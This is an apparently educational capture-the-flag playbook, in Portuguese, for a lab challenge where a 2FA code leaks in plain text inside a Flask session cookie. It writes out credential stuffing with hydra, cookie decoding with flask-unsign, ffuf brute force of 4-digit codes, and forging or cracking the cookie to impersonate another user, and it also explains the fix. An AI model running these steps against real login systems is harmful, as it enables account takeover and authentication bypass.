# mt7 — Dinastia Treasury: credencial da lista → 2FA cujo código vai **dentro** do cookie `sid`

> Playbook reconstruído a partir do segundo write-up. O colega parou no ecrã do código; a análise
> depois do exame, com os cookies que ele próprio capturou, **confirma** a vulnerabilidade: o código
> de 4 dígitos está em claro no cookie de sessão Flask ([log](../evidence/logs/mt7-treasury.md),
> [screenshot](../evidence/screenshots/mt7-sid-cookie.png), [decode_cookie.py](decode_cookie.py)).

| | |
|---|---|
| Tipo | broken auth / sessão (bypass de 2FA) |
| Alvo | `http://mt7.chal.deti:8086` |
| CWEs dados | CWE-307, CWE-347 |
| Dificuldade | ? |
| Flag | não obtida (o bypass está confirmado, falta entrar e ler a consola) |
| Dado com o chall | [creds.txt](creds.txt) — 20 pares `user:password` ("treasury combo dump") |

## TL;DR (para o exame)

1. Login com um par da lista (`jsilva:Tesouraria2022!` passou o 1.º fator).
2. Ecrã "4-digit verification code" → **ler o cookie `sid`**: começa por `.` = payload Flask
   comprimido. `flask-unsign --decode --cookie '<sid>'` →
   `{"pending_code":"8326","pending_exp":"…","pending_uid":2}`.
3. Escrever o `pending_code` antes do `pending_exp` → dentro → consola/saldos → flag.

Plano B (se o código não estivesse no cookie): CWE-307 = 10 000 códigos sem limite → `ffuf` com
`seq -w 0000 9999`. CWE-347: ver se o servidor aceita o cookie com o payload mudado
(`pending_uid` de outro utilizador) — se a flag estiver na conta de outro uid.

## Como reconhecer

- Login em dois passos (password, depois código) + CWE-307 = o 2.º fator é atacável (força bruta
  ou fuga).
- CWE-347 + cookie com o formato `xxx.yyy.zzz` = cookie **assinado**: assinado ≠ cifrado → o
  payload lê-se sempre. Primeiro **ler**, só depois pensar em forjar.
- "Resend code" muda o cookie = o código vive no cookie.

## Como confirmar (é vulnerável?)

| Envia | Vês | Conclusão |
|---|---|---|
| login `jsilva` / `Tesouraria2022!` | "4-digit verification code" + `Set-Cookie: sid=.eJ…` | 1.º fator passou |
| `flask-unsign --decode --cookie '<sid>'` (ou `python -I decode_cookie.py '<sid>'`) | `{"pending_code":"8326",…}` | **código em claro no cookie** (CWE-312) |
| "resend code" e decode outra vez | outro `pending_code` (`0067`) | o código acompanha o cookie, confirmado |
| enviar o código lido | entra na consola | bypass do 2FA |
| 20 códigos errados seguidos | nunca bloqueia | CWE-307 (plano B viável) |
| cookie com `pending_uid` mudado e a assinatura antiga | aceite? | se sim: CWE-347 (assinatura não verificada) |

## Passo a passo

### 1. Primeiro fator
```bash
export T=http://mt7.chal.deti:8086
grep -v '^#' challenges/midterm-2026/mt7-treasury/creds.txt > combos.txt
hydra -C combos.txt -s 8086 mt7.chal.deti http-post-form '/login:username=^USER^&password=^PASS^:F=nvalid'
```
(ver os nomes dos campos e a mensagem de erro em F12 → Network primeiro; com o browser basta o
primeiro par da lista, como fez o colega.)

### 2. Ler o código no cookie
```bash
curl -s -c j -d 'username=jsilva&password=Tesouraria2022!' $T/login -o /dev/null
SID=$(awk '$6=="sid"{print $7}' j)
flask-unsign --decode --cookie "$SID"
python -I challenges/midterm-2026/mt7-treasury/decode_cookie.py "$SID"          # sem flask-unsign
```
À mão: tirar o `.` inicial, ficar com a parte até ao 2.º ponto, base64url-decode e **zlib
decompress** (foi o passo que faltou ao colega: sem o zlib só se vê lixo). CyberChef: "From
Base64" (URL-safe) → "Zlib Inflate".

### 3. Entrar
```bash
curl -s -b j -c j -d "code=<pending_code>" $T/verify -i | head -20    # o caminho/campo reais vêm do formulário
curl -s -b j $T/ | grep -o 'flag{[^}]*}'
```
Ler tudo na consola (saldos, pedidos de transferência): a flag pode estar num deles, ou exigir
uma ação (aprovar/criar uma transferência).

### 4. Plano B — força bruta do código (CWE-307)
```bash
seq -w 0000 9999 > codes.txt
ffuf -u $T/verify -X POST -H 'Content-Type: application/x-www-form-urlencoded' -d 'code=FUZZ' \
     -b "sid=$SID" -w codes.txt -fr 'nvalid|incorrect' -mc all
```
O código expira (`pending_exp`, ~minutos): pedir um novo e correr outra vez se acabar o tempo.

### 5. CWE-347 — outra conta
Se a flag for de outro utilizador (ex.: admin, uid 1): mudar `pending_uid` no payload e reenviar com a
assinatura antiga (a app pode não verificar), ou crackar a chave
(`flask-unsign --unsign --cookie "$SID" --wordlist wordlists/secrets/flask-secret-keys.txt`) e
assinar `{"pending_code":"0000","pending_exp":"…","pending_uid":1}`.

## Payload / exploit final (provável)

```bash
flask-unsign --decode --cookie "$SID"      # → pending_code
# escrever esse código no formulário do 2FA → consola → flag
```

## Porque funciona

O Flask guarda a sessão **no cookie**: assinada (não se pode alterar sem a chave) mas não cifrada
(qualquer um a lê). A app pôs o código do 2.º fator na sessão, por isso entrega o segredo à
pessoa que ele devia testar.

## Correção

Guardar o código pendente no servidor (BD/cache) com a sessão a levar só um id opaco; limitar
tentativas e invalidar o código depois de usado/expirado; dados sensíveis num cookie só com
cifra autenticada, não apenas assinatura.

## Becos sem saída / notas

- O colega pensou em `alg:none`/forjar: isso é JWT, e o cookie é Flask. **Ler antes de forjar.**
- A tentativa de decode "não dava nada" porque faltou o zlib (o `.` inicial indica compressão).
- `curl` para "voltar ao login" falhou: com o browser a sessão a meio do 2FA fica no cookie; usar
  o mesmo cookie jar (`-b j -c j`) do princípio ao fim.

## Notas relacionadas

- [client-side-trust → signed framework cookies](../../../03-auth/client-side-trust.md#signed-framework-cookies) · [tools/flask-unsign](../../../tools/flask-unsign.md) · [brute-force](../../../03-auth/brute-force.md)
- paths: [auth-login §10 second factor](../../../paths/auth-login.md#10-a-second-factor-one-time-code--2fa) · [auth-escalate §1](../../../paths/auth-escalate.md#1-what-carries-your-identity-decode-before-you-touch)
